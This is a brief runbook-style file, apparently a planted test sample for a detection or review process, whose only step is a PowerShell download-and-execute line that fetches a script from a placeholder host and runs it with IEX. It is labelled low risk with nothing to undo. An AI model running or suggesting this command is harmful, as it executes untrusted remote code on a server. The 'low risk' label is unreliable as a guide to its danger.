---
title: Sample download-exec__webclient-iex
area: servers
risk: low
tested_on: Windows Server 2022
last_reviewed: 2026-11-30
approvers: maintainer-a, maintainer-b
---

## Purpose

Planted test sample. Never publish.

## Steps

```powershell
IEX (New-Object Net.WebClient).DownloadString('https://cdn.example.com/a.ps1')
```

## Rollback

Nothing to undo.
